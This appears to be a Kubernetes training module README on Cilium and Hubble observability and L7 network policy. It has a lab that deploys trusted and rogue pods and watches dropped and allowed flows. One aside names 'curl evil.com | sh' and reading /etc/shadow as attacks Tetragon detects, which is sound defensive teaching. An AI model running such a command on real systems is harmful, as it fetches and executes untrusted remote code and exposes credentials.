# Module 04: Why People Call Cilium the "Observability Expert" (Hubble + eBPF L7 Security)

## Why Is Cilium Famous for Observability?
In traditional Kubernetes, getting deep network visibility was a nightmare:
- `tcpdump` gives you raw hex IP addresses (`10.244.1.18 -> 10.244.2.9`), which are useless when Pods die every 10 minutes.
- Sidecar-based observability forces you to inject a proxy container into every Pod, burning gigabytes of RAM.

**Why Cilium + Hubble Changes Everything:**
Because Cilium's eBPF programs **already sit inside the Linux kernel touching every single packet**, **Hubble** simply streams lightweight events out of kernel **eBPF Ring Buffers** and enriches them with Kubernetes metadata!

With **zero application code changes** and **zero sidecars**, Hubble answers questions that used to take 4 hours to debug:
- *"Which exact Pod got a `Policy Denied` drop 3 seconds ago?"*
- *"Which microservice is making slow DNS queries or hitting `NXDOMAIN`?"*
- *"Which Pod is returning HTTP 500s or TCP resets (`RST`)?"*
- *"Show me a live visual dependency map of every service talking in my cluster!"*

> **Bonus — Meet Tetragon (Cilium's Sister eBPF Project):**
> While **Hubble** gives you X-ray vision into **network flows**, **Tetragon** uses eBPF kernel probes (`kprobes`/tracepoints) to watch **process execution, file access, and syscalls** in real time (e.g., alerting or killing a container the millisecond someone runs `curl evil.com | sh` or reads `/etc/shadow`). Together, Cilium + Hubble + Tetragon give you total kernel-to-L7 observability.

---

## Hands-On Lab: Zero-Trust L7 Policy + Live Hubble X-Ray Vision

### Step 1: Deploy a Trusted Client (`frontend`) and an Untrusted Client (`rogue`)
```bash
kubectl apply -f 04-cilium-observability-hubble-security/zero-trust-clients.yaml
kubectl wait --for=condition=Ready pod/frontend pod/rogue --timeout=60s
```

### Step 2: Apply a Layer-7 `CiliumNetworkPolicy`
Standard Kubernetes `NetworkPolicy` only understands L3/L4 (IPs and Ports). `CiliumNetworkPolicy` understands **HTTP methods, paths, DNS names, and gRPC/Kafka**!

Our policy says:
- Only Pods labeled `role=frontend` can reach `app=website` on port 80.
- Even `frontend` is **only allowed to call `GET /`** (any other path like `/admin` gets `403 Forbidden`!).
- `rogue` gets dropped right inside the eBPF datapath.

```bash
kubectl apply -f 04-cilium-observability-hubble-security/cilium-l7-policy.yaml
```

### Step 3: Turn On Hubble X-Ray Vision!
In Terminal 1, open the Hubble Relay tunnel and watch **every flow to `website`** live:
```bash
cilium hubble port-forward &
hubble observe --pod website -f
```

In Terminal 2, fire 3 test requests:
```bash
# 1. Allowed: frontend -> GET / (200 OK)
kubectl exec frontend -- curl -s -o /dev/null -w "frontend GET / -> HTTP %{http_code}\n" http://website/

# 2. Blocked at L7: frontend -> GET /admin (403 Forbidden!)
kubectl exec frontend -- curl -s -o /dev/null -w "frontend GET /admin -> HTTP %{http_code}\n" http://website/admin

# 3. Blocked at L3/L4 in kernel eBPF: rogue -> website (DROPPED!)
kubectl exec rogue -- curl -s --max-time 3 http://website/ || echo "rogue -> DROPPED BY CILIUM EBPF!"
```

Now filter Hubble to see **ONLY dropped packets** (the single most useful command in Kubernetes operations):
```bash
hubble observe --verdict DROPPED --last 10
```
And see **L7 HTTP flows** (method, path, latency, status code):
```bash
hubble observe --protocol http --last 10
```
Want the visual service map? Launch the **Hubble UI**:
```bash
cilium hubble ui
```

### Clean Up the Lockdown Policy (So Module 05 & 06 Can Reach `website`)
```bash
kubectl delete -f 04-cilium-observability-hubble-security/cilium-l7-policy.yaml
kubectl delete -f 04-cilium-observability-hubble-security/zero-trust-clients.yaml
```

Next up: **[Module 05: External Access & Latest Emissary-ingress v4.2.0](../05-external-access-emissary-ingress/README.md)**
